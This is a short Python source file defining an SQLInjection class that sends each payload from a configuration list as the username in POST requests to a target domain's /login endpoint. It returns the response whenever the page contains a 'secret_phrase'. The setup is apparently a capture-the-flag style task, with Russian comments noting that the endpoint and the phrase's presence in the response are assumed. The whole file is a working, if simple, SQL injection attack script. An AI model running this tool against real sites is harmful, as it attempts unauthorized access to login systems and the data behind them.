import requests
from src.logger import Logger

class SQLInjection:
    def __init__(self, domain, config, logger: Logger):
        self.domain = domain
        self.config = config
        self.logger = logger
    
    def try_injection(self, payload):
        try:
            url = f"http://{self.domain}/login"  # Предполагаемый эндпоинт
            data = {"username": payload, "password": "dummy"}
            response = requests.post(url, data=data)
            if "secret_phrase" in response.text:  # Предполагается, что фраза возвращается в ответе
                return response.text
            return None
        except requests.RequestException as e:
            self.logger.log_error(f"SQL Injection attempt failed: {str(e)}")
            return None
    
    def start(self):
        self.logger.log_info(f"Starting SQL injection on {self.domain}")
        for payload in self.config["payloads"]:
            result = self.try_injection(payload)
            if result:
                return result
        return None